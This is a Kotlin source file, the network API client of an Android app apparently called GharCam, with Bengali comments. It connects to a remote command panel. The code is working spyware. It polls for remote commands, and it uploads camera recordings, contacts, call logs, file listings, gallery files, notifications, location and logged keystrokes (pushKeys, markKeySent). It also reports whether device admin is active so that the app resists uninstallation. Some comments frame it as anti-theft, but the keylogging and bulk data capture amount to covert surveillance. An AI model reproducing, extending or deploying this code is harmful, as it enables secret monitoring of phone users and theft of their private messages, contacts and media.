package com.gharcam.app

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.BatteryManager
import android.os.Build
import org.json.JSONObject
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

/** Cloudflare Worker API-র সাথে কথা বলে। */
class Api(private val ctx: Context, private val prefs: Prefs) {

    data class Command(
        val id: String,
        val type: String,
        val camera: String,
        val duration: Int,
        val payload: String?,
    )

    private fun open(
        path: String,
        method: String,
        readTimeoutMs: Int = 180000,
    ): HttpURLConnection {
        val conn = URL(prefs.serverUrl.trimEnd('/') + path).openConnection() as HttpURLConnection
        conn.requestMethod = method
        conn.connectTimeout = 15000
        conn.readTimeout = readTimeoutMs
        conn.setRequestProperty("X-Device-Token", prefs.deviceToken)
        // নিজের ফোনের আইডি — প্যানেলে একাধিক ফোন আলাদা করে চেনার জন্য
        conn.setRequestProperty("X-Device-Id", prefs.deviceId)
        conn.setRequestProperty("Accept", "application/json")
        conn.setRequestProperty("User-Agent", "GhorCam/1.0 Android/" + Build.VERSION.RELEASE)
        return conn
    }

    private fun drain(conn: HttpURLConnection) {
        try {
            conn.errorStream?.use { it.readBytes() }
        } catch (_: Exception) {
        }
    }

    /** ফোন বেঁচে আছে — সার্ভার এই সময় দেখে অনলাইন/অফলাইন ঠিক করে। */
    fun heartbeat(): Boolean {
        return try {
            val conn = open("/api/device/heartbeat", "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject()
                .put("label", prefs.deviceLabel.ifBlank { prefs.deviceModel })
                .put("model", prefs.deviceModel)
                .put("android", Build.VERSION.RELEASE)
                .put("rooted", isRooted())
                .put("battery", batteryLevel())
                .put("network", networkType())
                .put("app", BuildConfig.VERSION_NAME)
                .put("admin", isAdminActive())
                .toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true
            } else {
                drain(conn)
                false
            }
        } catch (e: Exception) {
            false
        }
    }

    /** ফোনে ডিভাইস অ্যাডমিন চালু আছে কি না (থাকলে অ্যাপ সহজে আনইনস্টল হয় না)। */
    fun isAdminActive(): Boolean {
        return try {
            val dpm = ctx.getSystemService(android.app.admin.DevicePolicyManager::class.java)
            dpm?.isAdminActive(ComponentName(ctx, AdminReceiver::class.java)) == true
        } catch (e: Exception) {
            false
        }
    }

    /**
     * বিপদ-সংকেত + শেষ জানা লোকেশন সার্ভারে পাঠায় (অ্যাডমিন বন্ধ হলে)।
     * ফোন চুরি হলে লোকেশনটা সবচেয়ে দামি তথ্য।
     */
    fun alert(event: String): Boolean {
        return try {
            val conn = open("/api/device/alert", "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("event", event)
            val loc = try {
                PhoneData.lastKnownLocation(ctx)
            } catch (e: Exception) {
                null
            }
            if (loc != null) {
                body.put("lat", loc.latitude)
                    .put("lng", loc.longitude)
                    .put("accuracy", Math.round(loc.accuracy).toInt())
            }
            val bytes = body.toString().toByteArray()
            conn.setFixedLengthStreamingMode(bytes.size)
            conn.outputStream.use { it.write(bytes) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true
            } else {
                drain(conn)
                false
            }
        } catch (e: Exception) {
            false
        }
    }

    /** প্যানেল থেকে পাঠানো ওয়ালপেপারের ছবিটা নামায়। */
    fun downloadWallpaper(commandId: String): ByteArray? = downloadDeviceFile("/api/device/wallpaper/", commandId)

    /** প্যানেল থেকে পাঠানো কথা-বলার অডিওটা নামায়। */
    fun downloadSpeak(commandId: String): ByteArray? = downloadDeviceFile("/api/device/speak/", commandId)

    private fun downloadDeviceFile(prefix: String, commandId: String): ByteArray? {
        return try {
            val conn = open(prefix + URLEncoder.encode(commandId, "UTF-8"), "GET")
            val code = conn.responseCode
            if (code !in 200..299) {
                drain(conn)
                conn.disconnect()
                null
            } else {
                val bytes = conn.inputStream.use { it.readBytes() }
                conn.disconnect()
                bytes
            }
        } catch (e: Exception) {
            null
        }
    }

    /** পরের কমান্ড নেয় (না থাকলে null)। সার্ভারে কমান্ডটি "running" হয়ে যায়। */
    fun nextCommand(): Command? {
        val conn = open("/api/device/command", "GET")
        val code = conn.responseCode
        if (code == 204) {
            conn.disconnect()
            return null
        }
        if (code !in 200..299) {
            drain(conn)
            conn.disconnect()
            return null
        }
        val text = conn.inputStream.bufferedReader().use { it.readText() }
        conn.disconnect()
        val o = JSONObject(text)
        return Command(
            o.getString("id"),
            o.getString("type"),
            o.optString("camera", "back"),
            o.optInt("duration", 0),
            o.optJSONObject("payload")?.toString(),
        )
    }

    fun finishCommand(id: String, ok: Boolean, error: String?) {
        try {
            val conn = open("/api/device/command/" + URLEncoder.encode(id, "UTF-8") + "/complete", "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("ok", ok).put("error", error ?: JSONObject.NULL).toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            val code = conn.responseCode
            if (code in 200..299) conn.inputStream?.close() else drain(conn)
        } catch (_: Exception) {
        }
    }

    /** ফাইল R2-তে আপলোড করে। */
    fun upload(
        file: File,
        mime: String,
        kind: String,
        durationSec: Int,
        camera: String?,
        commandId: String?,
        source: String? = null,
        name: String? = null,
    ): Pair<Boolean, String?> {
        var query = "/api/device/media?kind=" + URLEncoder.encode(kind, "UTF-8") +
            "&duration=" + durationSec
        if (!camera.isNullOrBlank()) query += "&camera=" + URLEncoder.encode(camera, "UTF-8")
        if (!commandId.isNullOrBlank()) query += "&commandId=" + URLEncoder.encode(commandId, "UTF-8")
        if (!source.isNullOrBlank()) query += "&source=" + URLEncoder.encode(source, "UTF-8")
        // ফাইল ম্যানেজার থেকে পাঠানো ফাইলের আসল নাম (ডাউনলোডের সময় কাজে লাগে)
        if (!name.isNullOrBlank()) query += "&name=" + URLEncoder.encode(name, "UTF-8")

        return try {
            // বড় ভিডিও ধীর ইন্টারনেটে গেলে সার্ভারের উত্তর আসতে দেরি হয়
            val conn = open(query, "POST", 600000)
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", mime)
            conn.setFixedLengthStreamingMode(file.length())
            file.inputStream().use { input ->
                conn.outputStream.use { out -> input.copyTo(out, 64 * 1024) }
            }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true to null
            } else {
                val msg = "HTTP $code"
                drain(conn)
                false to msg
            }
        } catch (e: Exception) {
            false to (e.message ?: "upload failed")
        }
    }

    /** কন্টাক্ট / কল লগের তালিকা সার্ভারে পাঠায়। */
    fun uploadDirectory(payload: JSONObject, commandId: String?): Pair<Boolean, String?> {
        var path = "/api/device/directory"
        if (!commandId.isNullOrBlank()) path += "?commandId=" + URLEncoder.encode(commandId, "UTF-8")
        return try {
            val conn = open(path, "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = payload.toString().toByteArray()
            conn.setFixedLengthStreamingMode(body.size)
            conn.outputStream.use { it.write(body) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true to null
            } else {
                drain(conn)
                false to "HTTP $code"
            }
        } catch (e: Exception) {
            false to (e.message ?: "directory upload failed")
        }
    }

    /** ফাইল ম্যানেজারের ফোল্ডার-তালিকা (ছোট JSON) সার্ভারে পাঠায়। */
    fun uploadFiles(snapshot: JSONObject, commandId: String?): Pair<Boolean, String?> {
        var path = "/api/device/files"
        if (!commandId.isNullOrBlank()) path += "?commandId=" + URLEncoder.encode(commandId, "UTF-8")
        return try {
            val conn = open(path, "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = snapshot.toString().toByteArray()
            conn.setFixedLengthStreamingMode(body.size)
            conn.outputStream.use { it.write(body) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true to null
            } else {
                drain(conn)
                false to "HTTP $code"
            }
        } catch (e: Exception) {
            false to (e.message ?: "files upload failed")
        }
    }

    /** গ্যালারির ছোট থাম্বনেইল পাঠায় (আসল ফাইল নয়)। */
    fun uploadThumb(
        file: File,
        kind: String,
        deviceMediaId: String,
        name: String,
        mime: String,
        postedAt: Long,
        durationSec: Int,
    ): Pair<Boolean, String?> {
        val query = "/api/device/media/thumb?kind=" + URLEncoder.encode(kind, "UTF-8") +
            "&deviceMediaId=" + URLEncoder.encode(deviceMediaId, "UTF-8") +
            "&name=" + URLEncoder.encode(name, "UTF-8") +
            "&mime=" + URLEncoder.encode(mime, "UTF-8") +
            "&postedAt=" + postedAt +
            "&duration=" + durationSec

        return try {
            val conn = open(query, "POST", 600000)
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "image/jpeg")
            conn.setFixedLengthStreamingMode(file.length())
            file.inputStream().use { input ->
                conn.outputStream.use { out -> input.copyTo(out, 64 * 1024) }
            }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true to null
            } else {
                drain(conn)
                false to "HTTP $code"
            }
        } catch (e: Exception) {
            false to (e.message ?: "thumb upload failed")
        }
    }

    /** অ্যাডমিন চাইলে আসল ফাইলটা নির্দিষ্ট মিডিয়া আইডিতে পাঠায়। */
    fun uploadFull(
        mediaId: String,
        file: File,
        mime: String,
        commandId: String?,
    ): Pair<Boolean, String?> {
        var path = "/api/device/media/" + URLEncoder.encode(mediaId, "UTF-8") + "/full"
        if (!commandId.isNullOrBlank()) {
            path += "?commandId=" + URLEncoder.encode(commandId, "UTF-8")
        }

        return try {
            val conn = open(path, "POST", 600000)
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", mime)
            conn.setFixedLengthStreamingMode(file.length())
            file.inputStream().use { input ->
                conn.outputStream.use { out -> input.copyTo(out, 256 * 1024) }
            }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true to null
            } else {
                drain(conn)
                false to "HTTP $code"
            }
        } catch (e: Exception) {
            false to (e.message ?: "full upload failed")
        }
    }

    /** নোটিফিকেশন ব্যাচ সার্ভারে পাঠায়। */
    fun pushNotifications(items: org.json.JSONArray): Boolean {
        if (items.length() == 0) return true
        return try {
            val conn = open("/api/device/notifications", "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("items", items).toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true
            } else {
                drain(conn)
                false
            }
        } catch (e: Exception) {
            false
        }
    }

    /** ফোন থেকে পাঠানো হোলে টাইপ করা লেখা ব্যাচ (JSON array of {t, at, app}) সার্ভারে পাঠায়। */
    fun pushKeys(items: org.json.JSONArray): Boolean {
        if (items.length() == 0) return true
        return try {
            val conn = open("/api/device/keys", "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("items", items).toString()
            conn.setFixedLengthStreamingMode(body.toByteArray().size)
            conn.outputStream.use { it.write(body.toByteArray()) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true
            } else {
                drain(conn)
                false
            }
        } catch (e: Exception) {
            false
        }
    }

    /** Send বাটনে চাপলে শেষ কী-লগ এন্ট্রিটা "পাঠানো হয়েছে" হিসেবে ট্যাগ হয়। */
    fun markKeySent(app: String, at: Long): Boolean {
        return try {
            val conn = open("/api/device/keys/sent", "POST")
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("app", app).put("at", at).toString()
            conn.setFixedLengthStreamingMode(body.toByteArray().size)
            conn.outputStream.use { it.write(body.toByteArray()) }
            val code = conn.responseCode
            if (code in 200..299) {
                conn.inputStream?.close()
                true
            } else {
                drain(conn)
                false
            }
        } catch (e: Exception) {
            false
        }
    }

    /** প্যানেলে "Rooted: Yes/No" দেখানোর জন্য সাধারণ চেক — su ফাইল বা test-keys। */
    private fun isRooted(): Boolean {
        val paths = arrayOf(
            "/system/app/Superuser.apk",
            "/sbin/su", "/system/bin/su", "/system/xbin/su",
            "/data/local/su", "/data/local/bin/su", "/data/local/xbin/su",
            "/system/sd/xbin/su", "/system/bin/failsafe/su", "/su/bin/su",
        )
        if (paths.any { File(it).exists() }) return true
        val tags = Build.TAGS ?: ""
        return tags.contains("test-keys")
    }

    private fun batteryLevel(): Int {
        return try {
            val intent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            if (level >= 0 && scale > 0) (level * 100) / scale else -1
        } catch (e: Exception) {
            -1
        }
    }

    private fun networkType(): String {
        return try {
            val cm = ctx.getSystemService(ConnectivityManager::class.java)
            val net = cm.activeNetwork
            val caps = if (net != null) cm.getNetworkCapabilities(net) else null
            when {
                caps == null -> "none"
                caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "wifi"
                caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "mobile"
                caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> "ethernet"
                else -> "other"
            }
        } catch (e: Exception) {
            "unknown"
        }
    }
}
